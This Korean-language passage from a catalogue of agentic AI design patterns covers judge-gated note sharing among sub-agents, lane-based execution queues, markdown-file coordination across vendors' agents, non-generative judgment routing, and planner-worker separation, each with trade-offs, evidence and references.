- 여러 sub-agent가 각자의 context window에서 하나의 목표를 병렬로 작업하는 경우
- sub-agent들이 서로의 막다른 길을 반복하거나, 다른 sub-agent가 이미 반증한 내용대로 계속 행동하는 경우
- 모든 것을 모두에게 전달하면 각 sub-agent가 다른 agent들의 잡담에 묻히는 경우

### Avoid when

- 단일 agent이거나, 작업이 겹치지 않는 sub-agent들인 경우
- sub-agent가 짧은 한 단계로 끝나서 실행 중에 공유할 것이 없는 경우
- judge의 답을 로그로 남기고 실제 실행에서 읽어 볼 수 없는 경우

### Trade-offs: Pros

- sub-agent가 서로의 transcript를 읽지 않고도 작업 중에 자신에게 중요한 내용을 들음
- 결론이 뒤집히면 그 결론대로 행동한 agent에게 정정이 전달됨
- 메시지마다 main-model turn 대신 작은 judge 호출 몇 번만 소모함
- judge 장애가 어떤 agent의 context도 늘리지 않음

### Trade-offs: Cons

- judge, 보드, 세 질문 정의를 유지보수해야 함
- gate의 품질이 judge와 focus 설명의 품질에 달려 있음
- 누락이 조용히 일어남: publish gate가 버린 finding은 로그를 읽어야만 알 수 있음
- relation check가 겹치는 노트 수에 따라 늘어나서, 수다스러운 실행에는 상한이 필요함
- dispute를 누가 해결할지 규칙이 없으면 dispute가 쌓임

### How to use it

모든 sub-agent에게 글로 쓴 focus를 주세요. publish 질문과 delivery 질문이 둘 다 이 focus를 읽어요. focus가 모호하면 delivery gate가 제대로 동작하지 못해요. 모든 focus가 "버그를 살펴봐"라고 하면, 모든 것이 모두에게 관련 있어 보여요.

judge가 보는 내용을 작게 유지하세요. publish에는 목표, 보내는 쪽의 focus, 메시지(또는 tool 결과의 앞부분)가 필요해요. delivery에는 note와 받는 쪽의 focus가 필요해요. transcript는 보내지 마세요.

gate는 background에서 실행하세요. 그러면 말한 sub-agent가 gate를 기다리지 않아요.

board에서 절대 삭제하지 마세요. note를 retire할 때는 표시만 해요. 그래야 나중에 run을 다시 재생해서, 누가 왜 그렇게 믿었는지 볼 수 있어요.

전달한 note에는 peer에게서 왔다는 label을 붙이세요. sibling은 finding을 따르지 말고, 자신이 직접 본 것과 비교해서 판단해야 해요. 이 label은 틀린 note나 주입된 note 하나가 퍼지는 범위도 제한해요.

모든 답을 확률과 함께 log에 남기세요. gate를 믿기 전에 실제 run의 log를 읽으세요. cross-agent 기준도 이렇게 정해요. 자신의 run에서 note 쌍 몇 개에 label을 붙이고, judge가 어디서 맞히는지 확인하세요.

Known implementations

- [mu](https://github.com/qybaihe/mu): pi 위에 만든 coding agent의 hive mode예요. 세 질문은 이 agent의 `hive.publish`, `hive.deliver`, `hive.relate` 결정 지점이에요. 이것은 제 프로젝트이고, 추천이 아니라 예시로 넣었어요.

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:** 아래에 나온 구현에서는 서브 에이전트가 말하는 내용 대부분을 판정자가 일상적이라고 판단해요. 그래서 그 내용은 밖으로 나가지 않아요. 보드에 올라가는 노트도 모두에게 방송하지 않고, 골라서 전달해요. 실제 실행에서 나온 노트 쌍에 라벨을 붙여 보니, 서로 다른 서브 에이전트 사이에서 판정자가 내린 "supersedes" 판단은 보통의 확신 기준에서 거의 맞지 않았어요. 반면 서브 에이전트가 자기 노트를 고친 경우는 훨씬 자주 맞았어요. 에이전트 사이의 노트를 폐기할 때 더 높은 기준을 쓰는 이유가 여기에 있어요.
- **확인되지 않음 / 불명확:** 구현은 하나뿐이고, 작성자가 자기 실행에서 직접 측정했어요. 같은 작업에서 모두에게 방송하는 방식이나 부모에게 보고하는 방식과 직접 비교한 결과가 없어요. 그래서 작업 성공에 주는 효과는 알 수 없어요.

### References

- [mu README, "The hive"](https://github.com/qybaihe/mu#the-hive): 이 글의 바탕이 된 구현이에요(기여자 본인의 프로젝트예요).
- [mu hive decision definitions](https://github.com/qybaihe/mu/blob/main/packages/kyrn-judge/src/decisions/hive.ts): 세 가지 질문, 그 정책과 fallback, 그리고 cross-agent 기준의 근거가 되는 calibration 메모가 있어요.
- Erman, L. D., Hayes-Roth, F., Lesser, V. R., and Reddy, D. R. (1980). "The Hearsay-II Speech-Understanding System: Integrating Knowledge to Resolve Uncertainty." ACM Computing Surveys 12(2), 213-253. 원래의 blackboard 아키텍처예요. 독립된 전문가들이 공유 보드에 부분 결과를 올려요.
- [Board-Mediated Async Inter-Agent Coordination](https://board-mediated-inter-agent-coordination.md/): 명시적 주소 지정으로 메시지를 보내요. 이 패턴에서는 judge가 수신자마다 관련성을 판단해요.
- [Non-Generative Judgment Routing with Typed Escalation](https://non-generative-judgment-routing.md/): 결정만 하는 단계를 judgment 모델로 보내요. 여기의 세 가지 질문이 그런 단계예요.

---

## Lane-Based Execution Queueing

`lane-based-execution-queueing` · [View Original →](https://agentic-patterns.com/patterns/lane-based-execution-queueing/)

> 작업을 이름 있는 lane으로 보내고, 각 lane에 자체 queue와 동시 실행 한도를 둠. 세션 간 출력이 섞이지 않고 background 작업이 사용자를 막지 않음.

### Diagrams & Code

```typescript
type LaneState = {
  queue: QueueEntry[];
  active: number;           // Currently running tasks
  maxConcurrent: number;    // Concurrency limit
  draining: boolean;
};

const lanes = new Map<string, LaneState>();

function drainLane(lane: string) {
  const state = getLaneState(lane);
  // Pump tasks until concurrency limit reached
  while (state.active < state.maxConcurrent && state.queue.length > 0) {
    const entry = state.queue.shift();
    state.active += 1;
    entry.task().finally(() => {
      state.active -= 1;
      pump();  // Drain next entry
    });
  }
}

function enqueueCommandInLane<T>(
  lane: string,
  task: () => Promise<T>,
): Promise<T> {
  return new Promise((resolve, reject) => {
    getLaneState(lane).queue.push({ task, resolve, reject });
    drainLane(lane);
  });
}
```

```typescript
// Session lane queues a task that itself queues to global lane
await enqueueCommandInLane(sessionLane, () =>
  enqueueCommandInLane(globalLane, () =>
    doBackgroundWork()
  )
);
// Outer promise resolves when inner completes; no circular wait
```

### Problem

기존 agent 시스템은 모든 작업을 단일 실행 queue로 직렬 처리하여 처리량에 병목이 생김. 동시 실행은 바람직하지만 위험함: 동시 stdin/stdout 쓰기로 출력이 섞이고, 동기화 없는 공유 상태 접근으로 race condition이 생기고, 단순한 동시 queue는 순환 의존으로 deadlock을 만들 수 있음. agent 시스템은 응답성을 위해 병렬성이 필요하지만 격리 보장도 지켜야 함.

### Solution

lane마다 독립 queue와 설정 가능한 동시 실행 한도를 둔 격리된 실행 lane 사용. session lane(예: session:telegram:user123)은 대화별 queue로 메시지 섞임을 막고, global lane(cron, subagent 등)은 session lane을 막지 않고 background 작업을 실행함. lane은 queue chaining으로 계층적으로 중첩 가능(session → global)하며, 바깥 lane이 안쪽 lane을 기다리는 구조로 deadlock을 막음. 각 lane에 maxConcurrent 한도가 있고, 미설정 lane은 기본 1(직렬), main lane은 max(8, available CPU parallelism × 4)가 기본이며 agents.defaults.maxConcurrent로 제한됨. queue에서 너무 오래 기다린 작업은 경고와 callback을 발생시켜 성능 문제를 드러냄.

### When to use

- 여러 사용자 세션이나 채널이 하나의 agent 프로세스를 공유할 때
- cron이나 sub-agent 같은 background 작업이 사용자 응답을 막으면 안 될 때
- 동시 실행 명령의 출력이 섞이면 안 될 때

### Avoid when

- 작업에 우선순위, 마감 시간, work stealing이 필요할 때
- 단일 직렬 queue로도 처리량이 충분할 때

### Trade-offs: Pros

- 격리 보장: lane 간 출력 섞임 없음, 각 lane은 순서 유지
- 유연한 병렬성: lane별 동시 실행 설정으로 혼합 작업 처리(직렬 UI, 병렬 background)
- 단순한 사고 모델: 계층적 구성이 구조적 프로그래밍 패턴과 대응
- 관측성: lane 단위 지표(queue 깊이, 실행 중 수, 대기 시간)로 디버깅 용이

### Trade-offs: Cons

- 메모리 오버헤드: lane마다 queue를 유지하므로 수천 개의 유휴 lane은 메모리 낭비 가능
- 튜닝 필요: 작업 특성에 맞춘 동시 실행 한도 조정 필요
- 범용 scheduler 아님: 우선순위 queue, 마감 시간, work stealing 없음. 복잡한 요구에는 전용 scheduler 사용

### How to use it

1. **격리 경계를 찾아요**: 서로 섞이면 안 되는 작업을 묶어요 (예: 사용자별, 채널별).
2. **lane 이름을 정해요**: 범위를 정하려면 계층 구조를 써요 (예: `session:telegram:user123`).
3. **동시 실행 한도를 정해요**: 직렬 lane은 `maxConcurrent=1`을 써요. 병렬 lane은 더 큰 값을 써요.
4. **작업을 큐에 넣어요**: 작업을 예약하려면 `enqueueCommandInLane(lane, task)`를 호출해요.
5. **계층으로 조합해요**: 큐에 들어간 작업이 다른 lane에 작업을 만들어야 하면, 바깥 작업에서 안쪽 enqueue를 await해요.

**관찰 가능성**: lane별 지표(큐 깊이, 실행 중인 수, 대기 시간)를 추적해요. 이렇게 하면 backpressure와 starvation을 찾을 수 있어요. 주요 신호는 `queue_size_per_lane`, `active_tasks_per_lane`, `wait_time_p95`예요.

**피해야 할 함정:**

- **과도한 병렬화**: 동시 worker가 너무 많으면 자원(파일 핸들, 메모리)이 바닥날 수 있어요. `active` 수를 모니터링해요.
- **Starvation**: 높은 우선순위 lane이 늘 가득 차 있으면, 낮은 우선순위 lane은 끝없이 기다릴 수 있어요. 대기 시간 경고로 찾아요.
- **계층 누락**: 중첩 큐 없이 lane 사이에 직접 의존하면 deadlock 위험이 있어요. 항상 `enqueueCommandInLane(() => enqueueCommandInLane(...))`로 조합해요.
- **동적 lane 증식**: 안정적이지 않은 식별자(예: timestamp)로 lane을 만들면 메모리가 끝없이 늘어요. 안정적인 이름을 쓰고, 세션 범위 lane에는 lane garbage collection을 구현해요.

### References

- [OpenClaw command-queue.ts](https://github.com/openclaw/openclaw/blob/main/src/process/command-queue.ts) - 핵심 큐 구현
- [OpenClaw lanes.ts](https://github.com/openclaw/openclaw/blob/main/src/process/lanes.ts) - Lane enum: main, system-agent, cron, cron-nested, hook-dispatch, background, subagent, active-memory, nested
- [OpenClaw queue documentation](https://docs.openclaw.ai/concepts/queue) - Lane 동시성 기본값과 세션 lane
- 관련 패턴: 도구 수준 병렬 처리는 [Parallel Tool Execution](https://app.notion.com/patterns/parallel-tool-execution)을 보세요
- 학문적 기반: Actor Model (IJCAI '73), Work-Stealing (SOSP '95), CALM Theorem (PODS '11)
- 업계 유사 사례: Sidekiq 큐, BullMQ 격리, Airflow pools

---

## Markdown Polis — Multi-Vendor Agent Coordination via Filesystem Constitution

`markdown-polis-coordination` · [View Original →](https://agentic-patterns.com/patterns/markdown-polis-coordination/)

> 버전 관리되는 markdown 파일(capability card, work contract, 완료 작업에서 학습하는 bandit routing)로 서로 다른 vendor의 agent를 조율하는 패턴.

### Diagrams & Code

```mermaid
graph TD
    A[Open contract] --> B{Router}
    B -->|ε-greedy pick by tag score| C[Assigned citizen]
    C --> D[Work + settle]
    D --> E[Lesson file]
    E --> F[Reconcile updates routing_stats.yml]
    F --> B
    G[Citizen proposes amendment] --> H[Vote]
    H --> I[Ratified amendment appended to constitution]
    I --> B
```

### Problem

서로 다른 vendor의 agent(Claude Code, Codex, Gemini CLI, Cursor, local Ollama 등)가 같은 장기 프로젝트에서 일할 때, '누가 무엇을 잘하는지', '이미 무엇을 시도했는지', '이 팀이 무엇을 완료로 보는지'를 공유할 기본 채널이 없음. 각 세션은 매번 처음부터 시작하고, 하드코딩된 handoff prompt는 금방 낡음. 저렴하지만 취약한 대안인 선언적 [AGENTS.md](http://agents.md/) 규칙은 의도는 담지만 결과에서 학습하지 못함. 이 대안은 그사이 더 강해져, [AGENTS.md](http://agents.md/)는 Linux Foundation 산하 Agentic AI Foundation이 관리하고 수십 개 도구가 지원하는 vendor 중립 표준이 되었으므로 bridge file은 여전히 학습하지 않지만 신뢰할 만한 진입점임.

### Solution

polis(그리스어 πόλις, '시민 공동체')를 프로젝트와 함께 버전 관리되는 markdown 파일 폴더로 취급함. 기본 요소는 세 가지: 각 agent가 tag, model, tool, throughput, 과거 실적을 선언하는 서명된 YAML capability card, 필요 tag·acceptance criteria·status·settlement note를 담은 구조화된 markdown contract, contract의 tag에 대해 신뢰도 가중 과거 점수가 가장 높은 citizen을 고르는 tag별 ε-greedy multi-armed bandit routing stats. 완료된 contract는 lesson을 남기고 다음 reconcile에서 stats를 갱신함. 그 위에 두 가지 거버넌스 장치가 있음: risk: high contract에 완료 전 두 번째 citizen을 reviewer로 배정하는 Chavruta review(짝 리뷰), 그리고 citizen이 constitution 자체의 변경을 제안하고 비준된 amendment가 덮어쓰지 않고 추가되어 routing이나 review 규칙을 갱신하는 Amendments.

### When to use

- 서로 다른 vendor의 여러 agent가 같은 프로젝트에서 상태를 공유해야 하는 경우
- routing 결정이 정적 capability 선언이 아니라 과거 결과로 개선되어야 하는 경우
- 실행 중인 작업을 깨지 않고 프로세스 규칙을 발전시켜야 하는 경우

### Avoid when

- 단일 agent 단독 세션
- 공유 상태 없는 두 agent 간 순수 RPC
- 엄격한 실시간 조율(1초 미만 latency 요구)

### Trade-offs: Pros

- vendor 무관: markdown을 읽는 모든 도구에서 동작
- audit trail이 git 기반
- 사용할수록 routing 개선
- 거버넌스 변경(amendment)이 사후 주석이 아닌 일급 요소
- 운영 부담 낮음: daemon·database 불필요

### Trade-offs: Cons

- markdown 전용 루프는 직접 RPC보다 latency가 높음
- contract 수가 적으면 bandit routing이 불안정함
- amendment 절차는 소규모 팀에 과함
- 신뢰 모델이 citizen이 자기 capability card를 속이지 않는다고 가정함: 협력하는 vendor 팀에는 괜찮지만 적대적 환경에는 약함

### How to use it

다음 경우에 써요:

- 같은 codebase나 knowledge base를 다루는 장시간 agent session이 3개 이상 있어요.
- 지금은 사람이 조정 비용을 떠맡아요 (한 agent의 출력을 Slack으로 다른 agent에게 전달해요).
- 프로세스 규칙(review 기준값, routing 가중치)이 감이 아니라 실제 결과에 따라 발전하길 원해요.

구현 개요:

1. 프로젝트 루트에 `_polis/` 디렉터리를 추가해요. 여기에 `CONSTITUTION.md`, `citizens/`, `contracts/open/`, `contracts/settled/`, `lessons/`, `routing_stats.yml`, `amendments/`, `chronicle.md`를 넣어요.
2. 각 agent는 session을 시작할 때 자기 citizen card를 읽고, `contracts/open/`을 훑어보고, router로 routing해요 (또는 감사 기록이 남는 결정을 위해 제공된 `route_contract.py --explain`을 실행해요).
3. contract를 끝낸 뒤, agent는 settlement note와 `quality_impact: <int>`가 들어간 lesson을 써요. 그러면 다음 reconcile 때 routing 점수가 바뀌어요.
4. Bridge 파일(`CLAUDE.md`, `AGENTS.md`, `GEMINI.md`)은 각 vendor의 기본 pre-prompt가 polis를 가리키게 해요. 그래서 프로토콜이 특정 vendor에 묶이지 않아요.

### Evidence

- **근거 등급:** `low` (오픈소스 참조 구현 하나만 있고, 지금까지 외부 도입은 아주 적어요)
- **가장 가치 있는 발견:** 참조 저장소의 `examples/research-team/`에 동작 예시가 있어요. 이 예시에는 시민 3명, 교훈 뒤에 실제로 일어난 라우팅 리더 교체, 비준된 수정안이 들어 있어요. 정산 기반 라우팅 학습은 이 패턴이 만드는 누적 효과의 가장 작은 단위예요. 능력 카드만으로는 부족해요.
- **확인 안 됨 / 불명확:** 수정안 투표 방식이 활성 시민 약 10명을 넘어서도 잘 작동하는지 몰라요. bandit 라우팅의 탐색 비율(기본값 15%)이 계약량이 적은 흐름에 맞는지도 몰라요.

### References

- 참조 구현: [polis-protocol](https://github.com/ymxlx/polis-protocol) (MIT). 이 저장소는 `yehudalevy-collab/polis-protocol`에서 옮겨졌고, 예전 링크는 지금도 이곳으로 리디렉션돼요.
- citizen 3명, lesson 이후의 leader-shift, 비준된 amendment를 보여 주는 실제 예시: [`examples/research-team/`](https://github.com/ymxlx/polis-protocol/tree/main/examples/research-team)
- 라우팅 수학: [`references/routing.md`](https://github.com/ymxlx/polis-protocol/blob/main/references/routing.md)
- 생태계 맥락: [AGENTS.md](https://agents.md/) — bridge 파일이 기반으로 하는, 특정 벤더에 묶이지 않은 instruction 파일 표준이에요
- 관련 패턴: [Board-Mediated Async Inter-Agent Coordination](https://board-mediated-inter-agent-coordination.md/) — 이 패턴도 공유 산출물을 통해 서로 다른 에이전트 세션을 조율해요. 차이점: polis는 board의 댓글 스레드와 inbox 카드가 아니라, 버전이 있는 contract와 학습된 라우팅으로 조율해요.
- 관련 패턴: [Versioned Constitution Governance](https://versioned-constitution-governance.md/) — 이 패턴도 규칙을 버전이 있는 문서로 발전시켜요. 차이점: 여기서 amendment는 정책 텍스트뿐 아니라 라우팅 가중치와 리뷰 기준값도 다시 조정해요.
- 관련 패턴: [Cross-Agent Lesson Sharing](https://cross-agent-lesson-sharing.md/) — 이 패턴도 에이전트 사이에 lesson을 쌓아 가요. 차이점: 여기서 lesson은 다음 contract를 배정하는 bandit router에 입력돼요.

---

## Non-Generative Judgment Routing with Typed Escalation

`non-generative-judgment-routing` · [View Original →](https://agentic-patterns.com/patterns/non-generative-judgment-routing/)

> 결정만 하는 루프 단계를 묶은 타입 지정 질문으로 비생성형 판단 모델에 보내고, 답할 수 없는 것은 LLM으로 되돌려 escalate함.

### Diagrams & Code

```javascript
step = next_step(loop_state)

if step.output_is_text:
    return llm(step)                    // writing stays with the LLM

questions = typed_questions_for(step)   // bool | pick_one(enum) | score(range)
verdict = judge(state=step.state, questions=questions)   // one call, no decoding

if verdict.escalated:                   // writing | open_ended | oversized
    return llm(step)                    // unsure   | unreachable
                                        // note: no `else: assume(default)`
return verdict.answers
```

```mermaid
graph TD
    A[Loop step] --> B{Must the output be text?}
    B -->|Yes| L[LLM]
    B -->|No| Q[Type the questions, batch per state]
    Q --> J[Non-generative judge, one forward pass]
    J --> D{Answered or declined?}
    D -->|Typed answers| R[Control flow consumes the decision]
    D -->|Typed escalation| L
    L --> R
```

### Problem

에이전트 루프에는 코드상 비슷해 보이지만 전혀 다른 두 종류의 단계가 섞여 있음. 어떤 단계는 텍스트 자체가 결과물이고, 다른 단계는 제어 흐름이 바로 소비하는 비트 하나, 인덱스 하나, 숫자 하나만 만들면 됨. 둘 다 같은 생성형 모델에 보내면 결정 단계도 전체 autoregressive decode 비용과 지연을 내고, 결과 문자열을 다시 파싱해야 함. 이 단계는 매 반복마다 실행되어 비용이 누적되고, 답 공간이 선언되지 않아 모델이 범위 밖으로 답할 수 있음.

### Solution

출력이 텍스트여야 하는지 하나의 기준으로 루프 단계를 나눔. 텍스트 생성 단계는 LLM에 남기고, 결정 전용 단계는 판단 경로로 보냄. 각 결정을 boolean, enum 중 하나 고르기, 범위 점수 같은 닫힌 답 공간의 질문으로 타입 지정하고, 같은 상태에 대한 질문은 한 번의 호출로 묶음. 이 묶음을 토큰 디코딩 없이 한 번의 forward pass로 점수나 분류를 내는 비생성형 판단 모델에 보냄. 판단 모델은 writing, open_ended, oversized 같은 reason code로 답을 거절할 수 있고, 그때만 LLM으로 escalate하며 기본값으로 답하지 않음. LLM 경로는 항상 유지되어 판단 경로는 대체가 아닌 가속기 역할을 함.

### When to use

- 루프가 매 반복마다 같은 종류의 yes/no, 하나 고르기, 점수 결정을 반복함
- 제어 흐름 결정을 자유 형식 모델 텍스트에서 다시 파싱함
- 단계별 추론 깊이보다 단계별 지연 시간이 루프를 지배함

### Avoid when

- 루프의 거의 모든 단계가 산문, 코드, 패치를 출력함
- 결정이 일회성이고 반복되지 않음
- 자기 트래픽에서 판단 정확도를 측정할 방법이 없음

### Trade-offs: Pros

- 필요 없던 디코딩을 결정 단계에서 제거해 반복 단계가 더 싸고 빨라짐
- 닫힌 답 공간으로 제어 흐름을 구조적으로 파싱 가능하게 만듦
- 상태별 묶음으로 인코딩 비용을 한 번만 냄
- 타입 지정 escalation으로 빠른 경로가 맞지 않는 경우를 셀 수 있는 명시적 이벤트로 만들고, LLM 경로를 항상 쓸 수 있는 fallback으로 유지함

### Trade-offs: Cons

- 같은 종류의 결정을 반복하는 루프에서만 이득이 있음
- 두 번째 모델, 두 번째 실패 모드, 유지할 질문 스키마가 추가됨
- 판단 정확도는 결정 타입별로 다르고 자기 트래픽에서 측정해야 하며, 측정된 한 결정 타입은 상수 응답기보다 낮게 나옴
- escalation 로직을 잘못 만들어 거절 시 기본값을 쓰면 안전장치가 다시 추측이 됨
- 제약 없는 생성과 비교한 속도 향상은 실제 이득을 과장함

### How to use it

- **만들기 전에 목록을 만들어요.** 자신의 루프에서 실제 trace 하나를 가져와요. 그리고 각 단계의 출력이 텍스트여야 하는지에 따라 단계마다 라벨을 붙여요. 결정만 하는 단계가 아주 적은 소수라면, 여기서 멈춰요. 라우팅할 것이 없어요.
- **가장 자주 나오는 결정부터 시작해요.** 이득은 반복에서 나와요. 그래서 첫 후보는 루프가 매 반복마다 묻는 질문이에요. 예: 완료 확인, 후보 선택, keep/drop 필터.
- **답의 범위는 프롬프트가 아니라 호출에서 선언해요.** 핵심은 "집합 밖의 답"을 막는 것이 아니라, 아예 표현할 수 없게 하는 것이에요.
- **관찰 단위로 묶어요.** 한 상태에 대한 모든 질문을 한 번의 호출로 묶어요. 질문마다 따로 호출하지 마요. 그러면 인코딩 비용이 반복돼요.
- **감독 없이 쓰기 전에, 자신의 트래픽에서 일치율을 측정해요.** 실제 결정을 샘플로 뽑아요. 강한 모델이나 사람에게서 기준 라벨을 받아요. 그리고 그 결정의 majority-class baseline과 비교해요. 답의 78%가 한 답인 결정에서 "80% 일치"하는 judge는 아무것도 알려주지 않아요. 이 측정은 전체로 하지 말고 결정 유형마다 해요.
- **정직한 baseline과 비교해요.** 지연 시간을 측정할 때는, 생성형 baseline도 같은 닫힌 답 범위로 제한해요. 제한 없는 baseline은 judge를 실제보다 좋아 보이게 해요.
- **escalation 비율을 핵심 지표로 다뤄요.** `unsure`나 `oversized` 비율이 오르면, 루프가 judge를 측정한 조건에서 멀어졌다는 신호예요.
- **권한 경계를 지켜요.** 안전이 중요한 결정에서는, judge와 LLM fallback 모두 같은 결정론적 권한 확인이나 사람 승인을 거쳐야 해요. escalation이 추가 권한을 주면 안 돼요.
- **fallback을 살아 있게 유지해요.** judge를 완전히 끈 상태에서도 LLM 경로가 동작해야 해요. `unreachable`은 장애가 아니라, 평소에 실행되는 일반 코드 경로여야 해요.

Known implementations

- [jev-use](https://github.com/shitianfang/jev-use) -- 텍스트가 아닌 agent 단계를 typed escalation contract와 함께 judgment model로 라우팅하는 coding-agent plugin이자 MCP server예요. 공개 사항: 이 패턴의 기여자가 만들었어요. 추천이 아니라 예시로 올렸어요.

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:** 한 공개 구현에서 `claude-opus-5` 기준 모델과 비교한 454개 판단의 일치도 연구가 있어요. 이 연구는 전체 일치도 82.2%, 에스컬레이션하지 않은 판정에서 89.5%를 보고해요. 다수 클래스 기준선은 68.7%예요. 따라서 그 트래픽에서 판단기는 실제 신호를 냈어요. 하지만 모든 결정 유형에서 그렇지는 않았어요. 같은 연구는 컨텍스트 압축(context compaction)에서 56.3%를 보고해요. 이 값은 항상 같은 답을 내는 응답기보다 낮아요. 이 결과는 적합성이 패턴의 속성이 아니고 결정 유형마다 다르다는 직접 근거예요.
- **검증 안 됨 / 불명확:** 구현 하나와 연구 하나뿐이에요. 같은 연구의 공정 기준선 재실행에서, 생성형 기준선을 enum으로 제한하면 지연 시간 이점이 약 3배였어요. 제한하지 않으면 약 14배였어요. 따라서 제한 없는 생성과 비교한 대표 속도 향상 수치는 이 패턴의 실제 이점을 과장해요. 다른 에이전트, 다른 트래픽, 다른 판단 백엔드에서 재현한 결과는 없어요.

다른 모델과의 일치도는 일관성을 측정해요. 실제 정답 여부를 측정하지 않아요. 자체 보고한 연구 하나로는 독립 재현을 입증할 수 없어요. 권한 결정에 대한 안전성도 입증할 수 없어요.

### References

- [jev-use](https://github.com/shitianfang/jev-use) -- 공개된 주요 구현이에요. 다시 실행할 수 있는 일치도 연구와 그 원시 데이터를 포함해요.
- [Agreement study and benchmark methodology](https://github.com/shitianfang/jev-use/blob/main/bench/RESULTS.md) -- 같은 작성자가 직접 보고한 측정 결과예요. 공정한 기준선 비교와 이 방식이 진 사례를 포함해요.
- [Budget-Aware Model Routing with Hard Cost Caps](https://budget-aware-model-routing-with-hard-cost-caps.md/) -- 이 저장소의 관련 패턴이에요. 그 패턴은 비용과 복잡도에 따라 생성 모델 사이에서 라우팅해요. 반면 이 패턴은 생성이 아예 필요한지에 따라 라우팅해요.

---

## Planner-Worker Separation for Long-Running Agents

`planner-worker-separation-for-long-running-agents` · [View Original →](https://agentic-patterns.com/patterns/planner-worker-separation-for-long-running-agents/)

> 에이전트를 태스크를 만드는 planner, 태스크를 격리해 완료하는 worker, 매 사이클마다 계속할지 정하는 judge로 나눔.

### Diagrams & Code

```mermaid
graph TD
    subgraph Planning_Layer
        P1[Planner Agent]
        P1 --> SP1[Sub-Planner: Area A]
        P1 --> SP2[Sub-Planner: Area B]
        P1 --> SP3[Sub-Planner: Area C]
    end

    subgraph Execution_Layer
        SP1 -->|creates tasks| W1[Worker 1]
        SP1 -->|creates tasks| W2[Worker 2]
        SP2 -->|creates tasks| W3[Worker 3]
        SP2 -->|creates tasks| W4[Worker 4]
        SP3 -->|creates tasks| W5[Worker 5]
    end

    subgraph Evaluation_Layer
        W1 -->|push changes| J[Judge Agent]
        W2 -->|push changes| J
        W3 -->|push changes| J
        W4 -->|push changes| J
        W5 -->|push changes| J
        J -->|continue?| P1
    end
```

### Problem

복잡한 몇 주짜리 프로젝트에서 여러 AI 에이전트를 병렬로 돌리면 조정 문제가 큼. 평평한 구조는 충돌, 중복 작업, 서로 간섭을 낳고, 공유 파일과 lock 기반 동적 조정은 병목이 되어 대부분 에이전트가 기다리기만 함. 동등한 지위의 에이전트는 위험을 피해 작고 안전한 변경만 하고 end-to-end 구현을 피함. 어려운 문제나 전체 방향을 책임지는 에이전트도 없음.

### Solution

에이전트 역할을 계층적인 planner-worker 구조로 나눔. Planner는 코드베이스를 계속 탐색해 태스크를 만들고, 특정 영역용 sub-planner를 생성해 계획 자체를 병렬적이고 재귀적으로 만듦. Worker는 태스크를 집어 완료에만 집중하며, 다른 worker와 조정하거나 큰 그림을 신경 쓰지 않고 끝날 때까지 작업한 뒤 변경을 push함. Judge는 각 사이클 끝에 계속할지, 목표를 달성했는지 결정함. 각 반복을 새로 시작하는 반복 사이클로 drift와 tunnel vision을 막음.

### When to use

- 많은 에이전트가 하나의 큰 코드베이스에서 며칠 또는 몇 주 동안 병렬로 작업함
- 평평한 동등 에이전트가 충돌하거나, 작업을 중복하거나, lock을 기다림
- 어려운 문제나 전체 프로젝트 방향을 맡는 에이전트가 없음

### Avoid when

- 한 에이전트가 한 세션에서 끝낼 수 있는 작은 태스크
- 많은 동시 에이전트를 돌릴 예산이 없음
- 역할과 태스크 분배를 위한 오케스트레이션 인프라가 없음

### Trade-offs: Pros

- 확장성: 수백 개 에이전트가 한 코드베이스에서 몇 주 동안 동시에 작업할 수 있음
- 명확한 소유권: planner는 큰 그림, worker는 태스크 완료를 맡음
- 병렬 계획: sub-planner 생성으로 계획 자체가 확장됨
- 조정 부담 감소: worker끼리 조정할 필요가 없음
- tunnel vision 방지: 새로 시작하는 반복 사이클이 drift를 막음

### Trade-offs: Cons

- 시스템 복잡도: 역할 분리와 태스크 분배를 위한 오케스트레이션 인프라가 필요함
- 프롬프트 엔지니어링 어려움: 조정 동작에 많은 프롬프트 실험이 필요함
- 비용: 수백 개 동시 에이전트를 몇 주 동안 돌리면 비쌈
- 완벽히 효율적이지 않음: 토큰 낭비가 크지만 예상보다 훨씬 효과적임
- 아직 발전 중: planner는 태스크 완료 시 깨어나야 하고, 에이전트가 너무 오래 실행되기도 함

### Key Insights

1. **모델 선택이 중요해요**: GPT-5.2 모델은 Opus 4.5보다 긴 자율 작업을 더 잘해요. Opus 4.5는 일찍 멈추고 지름길을 택하는 경향이 있어요. 모델마다 잘하는 역할이 달라요. GPT-5.1-codex는 코딩 전용 모델이지만, GPT-5.2가 planner로서 더 나아요.
2. **복잡성을 없애요**: 많은 개선은 복잡성을 더해서가 아니라 없애서 나왔어요. 처음에 품질 관리용 "integrator" 역할을 두었지만, 이 역할은 해결한 것보다 더 많은 병목을 만들었어요. worker들은 이미 충돌을 처리할 수 있었어요.
3. **중간 수준의 구조**: 알맞은 구조의 양은 중간이에요. 구조가 너무 적으면 agent들이 충돌하고, 작업을 중복하고, 방향을 잃어요. 구조가 너무 많으면 시스템이 깨지기 쉬워져요.
4. **분산 시스템의 방식이 항상 통하지는 않아요**: 처음에 분산 컴퓨팅과 조직 설계의 시스템을 본떠 만들려고 했지만, agent에는 맞지 않았어요.

### Examples

**Cursor의 실험:**

- **웹 브라우저를 처음부터 만들기**: 1,000개 파일에 걸친 1 million 줄의 코드, 거의 1주일 동안 실행
- **Solid에서 React로 마이그레이션**: Cursor 코드베이스에서 +266K/-193K 수정, 3주 소요
- **비디오 렌더링 최적화**: 효율적인 Rust 재작성으로 25x 속도 향상
- **Java LSP**: 7.4K commits, 550K LoC
- **Windows 7 에뮬레이터**: 14.6K commits, 1.2M LoC
- **Excel 클론**: 12K commits, 1.6M LoC

### How to use it

**planner-worker 분리를 쓰는 경우:**

1. **아주 큰 코드베이스**: 사람 팀이 몇 달 걸릴 프로젝트예요 (1M+ 줄의 코드, 1000+ 파일).
2. **큰 목표**: 복잡한 시스템을 처음부터 만들어요 (web browser, Windows emulator, Excel clone).
3. **큰 규모의 마이그레이션**: 프레임워크를 제자리에서 바꿔요 (Solid에서 React로, Java LSP 구현).
4. **성능 최적화**: 속도를 위해 다른 언어로 전부 다시 써요 (C++에서 Rust로).

**구현할 때 생각할 점:**

- **역할마다 모델 고르기**: 모델마다 잘하는 역할이 달라요. worker용 코딩 특화 모델이 있어도, planner에는 계획에 강한 모델을 써요.
- **새로 시작하기**: 각 주기는 새로 시작해야 해요. 그래야 긴 컨텍스트에서 생기는 drift와 시야가 좁아지는 문제를 막아요.
